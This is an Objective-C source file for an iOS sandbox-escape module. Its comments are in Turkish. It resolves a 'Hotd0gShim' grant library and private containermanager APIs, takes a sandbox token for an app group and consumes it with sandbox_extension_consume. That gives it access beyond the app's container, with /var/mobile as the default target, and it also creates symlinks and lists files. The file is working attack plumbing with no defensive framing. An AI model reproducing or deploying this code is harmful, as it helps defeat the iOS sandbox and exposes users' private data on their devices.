#import <Foundation/Foundation.h>
#include <dlfcn.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <unistd.h>

#if __has_include(<xpc/xpc.h>)
#include <xpc/xpc.h>
#else
typedef void *xpc_object_t;
extern xpc_object_t xpc_string_create(const char *string);
#endif

#include "sandbox_escape.h"
#include "AppGroupManager.h"

// Hotd0gShim fonksiyon imzaları (dinamik çözümleme için)
typedef NSDictionary *(*hd_connect_fn)(void);
typedef NSDictionary *(*hd_grant_fn)(NSString *path);
typedef NSDictionary *(*hd_status_fn)(NSString *path);
typedef NSArray<NSDictionary *> *(*hd_list_fn)(NSString *path);

// ContainerManager fonksiyon imzaları
typedef void *(*container_query_create_fn)(void);
typedef void (*container_query_set_class_fn)(void *, uint64_t);
typedef void (*container_query_set_identifiers_fn)(void *, xpc_object_t);
typedef void (*container_query_set_flags_fn)(void *, uint64_t);
typedef void (*container_query_set_part_fn)(void *, uint64_t);
typedef void *(*container_query_get_single_result_fn)(void *);
typedef void (*container_query_free_fn)(void *);
typedef char *(*container_copy_sandbox_token_fn)(void *);

static NSString *_currentGroup = nil;
static NSString *_fallbackBaseDir = nil;

static hd_connect_fn resolve_hd_connect(void) {
    return (hd_connect_fn)dlsym(RTLD_DEFAULT, "hd_connect");
}

static hd_grant_fn resolve_hd_grant(void) {
    return (hd_grant_fn)dlsym(RTLD_DEFAULT, "hd_grant");
}

static hd_status_fn resolve_hd_status(void) {
    return (hd_status_fn)dlsym(RTLD_DEFAULT, "hd_status");
}

static hd_list_fn resolve_hd_list(void) {
    return (hd_list_fn)dlsym(RTLD_DEFAULT, "hd_list");
}

int64_t se_init(const char *target_path) {
    NSString *targetStr = target_path ? [NSString stringWithUTF8String:target_path] : @"/var/mobile";
    NSLog(@"[SE] se_init başlatıldı (hedef: %@)", targetStr);

    // 1. Öncelik: Hotd0gShim (hd_connect / hd_grant) mevcutsa dene
    hd_connect_fn fn_connect = resolve_hd_connect();
    hd_grant_fn fn_grant = resolve_hd_grant();
    if (fn_connect && fn_grant) {
        NSDictionary *connRes = fn_connect();
        NSLog(@"[SE] hd_connect sonucu: %@", connRes);
        NSDictionary *grantRes = fn_grant(targetStr);
        NSLog(@"[SE] hd_grant sonucu: %@", grantRes);

        if ([grantRes[@"ok"] boolValue] || [grantRes[@"granted"] boolValue]) {
            _fallbackBaseDir = targetStr;
            return 2; // Hotd0g shim aktif handle
        }
    }

    // 2. Öncelik: ContainerManager App Group sorgusu
    void *mgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
    if (mgr) {
        container_query_create_fn query_create = (container_query_create_fn)dlsym(mgr, "container_query_create");
        container_query_set_class_fn query_set_class = (container_query_set_class_fn)dlsym(mgr, "container_query_set_class");
        container_query_set_identifiers_fn query_set_group_identifiers = (container_query_set_identifiers_fn)dlsym(mgr, "container_query_set_group_identifiers");
        container_query_set_flags_fn query_set_flags = (container_query_set_flags_fn)dlsym(mgr, "container_query_operation_set_flags");
        container_query_set_part_fn query_set_part = (container_query_set_part_fn)dlsym(mgr, "container_query_operation_set_part");
        container_query_get_single_result_fn query_get_single_result = (container_query_get_single_result_fn)dlsym(mgr, "container_query_get_single_result");
        container_query_free_fn query_free = (container_query_free_fn)dlsym(mgr, "container_query_free");
        container_copy_sandbox_token_fn copy_sandbox_token = (container_copy_sandbox_token_fn)dlsym(mgr, "container_copy_sandbox_token");
        int64_t (*ext_consume)(const char *) = (int64_t (*)(const char *))dlsym(RTLD_DEFAULT, "sandbox_extension_consume");

        if (query_create && query_set_class && query_set_group_identifiers &&
            query_set_flags && query_set_part && query_get_single_result &&
            query_free && copy_sandbox_token) {
            void *query = query_create();
            if (query) {
                const char *grp = _currentGroup ? _currentGroup.UTF8String : "group.cc.forcequit.worse-query";
                xpc_object_t identifier = xpc_string_create(grp);
                query_set_group_identifiers(query, identifier);
                query_set_class(query, 7);
                query_set_part(query, 3);
                query_set_flags(query, 0x0000008000000000ULL);

                void *result = query_get_single_result(query);
                if (result) {
                    char *token = copy_sandbox_token(result);
                    int64_t handle = (token && ext_consume) ? ext_consume(token) : 1;
                    if (token) free(token);
                    query_free(query);
                    dlclose(mgr);
                    return handle >= 0 ? handle : 1;
                }
                query_free(query);
            }
        }
        dlclose(mgr);
    }

    // 3. Fallback: Uygulamanın kendi izinli konteyner çalışma alanı
    NSString *baseDir = [NSTemporaryDirectory() stringByAppendingPathComponent:@"se_workspace"];
    NSError *error = nil;
    if (![[NSFileManager defaultManager] createDirectoryAtPath:baseDir
                                   withIntermediateDirectories:YES
                                                    attributes:nil
                                                         error:&error]) {
        NSLog(@"[SE] HATA: Çalışma dizini oluşturulamadı: %@", error.localizedDescription);
        return -4;
    }

    _fallbackBaseDir = baseDir;
    NSLog(@"[SE] Fallback aktif: Lokal konteyner moduna geçildi -> %@", _fallbackBaseDir);
    return 1;
}

bool se_create_symlink(const char *target_path, const char *link_path) {
    if (!target_path || !link_path) return false;

    NSString *grp = _currentGroup ? _currentGroup : @"group.cc.forcequit.worse-query";
    AppGroupManager *manager = [AppGroupManager managerWithGroup:grp];
    if (manager) {
        return [manager createSymbolicLinkAtPath:@(link_path)
                             withDestinationPath:@(target_path)
                                           error:nil];
    }

    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:@(link_path) error:nil];
    return [fm createSymbolicLinkAtPath:@(link_path)
                    withDestinationPath:@(target_path)
                                  error:nil];
}

bool se_remove_symlink(const char *link_path) {
    if (!link_path) return false;

    NSString *grp = _currentGroup ? _currentGroup : @"group.cc.forcequit.worse-query";
    AppGroupManager *manager = [AppGroupManager managerWithGroup:grp];
    if (manager) {
        NSError *error = nil;
        return [manager removeItemAtPath:@(link_path) error:&error];
    }

    NSError *error = nil;
    BOOL removed = [[NSFileManager defaultManager] removeItemAtPath:@(link_path) error:&error];
    return removed || (error.code == NSFileNoSuchFileError);
}

const char *se_get_group(void) {
    if (_currentGroup.length > 0) return _currentGroup.UTF8String;
    if (_fallbackBaseDir.length > 0) return _fallbackBaseDir.UTF8String;
    return NULL;
}

bool se_set_group(const char *group_id) {
    if (!group_id || group_id[0] == '\0') return false;

    NSString *newGroupId = [NSString stringWithUTF8String:group_id];
    NSString *current = _currentGroup ? _currentGroup : @"group.cc.forcequit.worse-query";
    AppGroupManager *manager = [AppGroupManager managerWithGroup:current];

    if (manager && [manager setCurrentGroup:newGroupId]) {
        _currentGroup = newGroupId;
        return true;
    }

    _currentGroup = newGroupId;
    return true;
}

void worse_query_release(int64_t handle) {
    if (handle <= 2) return;
    int (*release_extension)(int64_t) =
        (int (*)(int64_t))dlsym(RTLD_DEFAULT, "sandbox_extension_release");
    if (release_extension) {
        release_extension(handle);
    }
}

void se_release(int64_t handle) {
    worse_query_release(handle);
}

NSArray<NSString *> *se_find_paths(const char *filter, uint64_t max_inode) {
    (void)max_inode;
    NSMutableArray<NSString *> *paths = [NSMutableArray array];
    NSString *filterStr = (filter && filter[0] != '\0') ? [NSString stringWithUTF8String:filter] : nil;

    // Hotd0gShim hd_list mevcutsa kullan
    hd_list_fn fn_list = resolve_hd_list();
    hd_status_fn fn_status = resolve_hd_status();
    if (fn_list && filterStr) {
        NSArray<NSDictionary *> *items = fn_list(filterStr);
        for (NSDictionary *item in items) {
            NSString *p = item[@"path"] ?: item[@"name"];
            if ([p isKindOfClass:[NSString class]] && p.length > 0 && ![paths containsObject:p]) {
                [paths addObject:p];
            }
        }
        if (paths.count == 0 && fn_status) {
            NSDictionary *st = fn_status(filterStr);
            if ([st[@"exists"] boolValue]) {
                [paths addObject:filterStr];
            }
        }
        if (paths.count > 0) return [paths copy];
    }

    // Fallback: Yerel çalışma alanı dizinini listele
    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *baseDir = _fallbackBaseDir ?: NSTemporaryDirectory();
    NSArray<NSString *> *entries = [fm contentsOfDirectoryAtPath:baseDir error:nil];

    for (NSString *entry in entries) {
        NSString *fullPath = [baseDir stringByAppendingPathComponent:entry];
        if (!filterStr || [fullPath containsString:filterStr]) {
            [paths addObject:fullPath];
        }
    }

    return [paths copy];
}
